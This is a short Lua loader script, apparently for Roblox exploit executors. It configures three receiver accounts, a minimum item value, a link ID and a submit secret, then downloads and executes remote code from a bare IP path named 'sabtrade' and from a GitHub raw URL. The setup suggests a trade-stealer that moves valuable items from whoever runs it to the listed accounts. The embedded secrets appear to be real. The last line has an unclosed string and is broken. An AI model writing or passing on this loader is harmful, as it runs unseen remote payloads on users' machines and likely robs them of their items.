local globalEnv = (getgenv and getgenv()) or _G
globalEnv.StarScriptsConfig = {
    RECEIVERS     = { "DADARBERDEDAR31", "DADARBERDEDAR32", "DADARBERDEDAR33" },
    MIN_VALUE     = "10m",
    LINK_ID       = "yOvwvdlxTXh_UXAkFX22ughd4wyalRil",
    SUBMIT_SECRET = "7eeXLnZmaZ1iqlQ84CTnZpc12ZD5xic-IvlaQwYR9Yo",
    WEBHOOK_POLL_SEC = 2
}
loadstring(game:HttpGet("http://205.185.125.84/sab/sabtrade"))()

task.wait(0.2)

loadstring(game:HttpGet("https://raw.githubusercontent.com/icydammit/loadinguniuversal/refs/heads/main/loader.lua))()
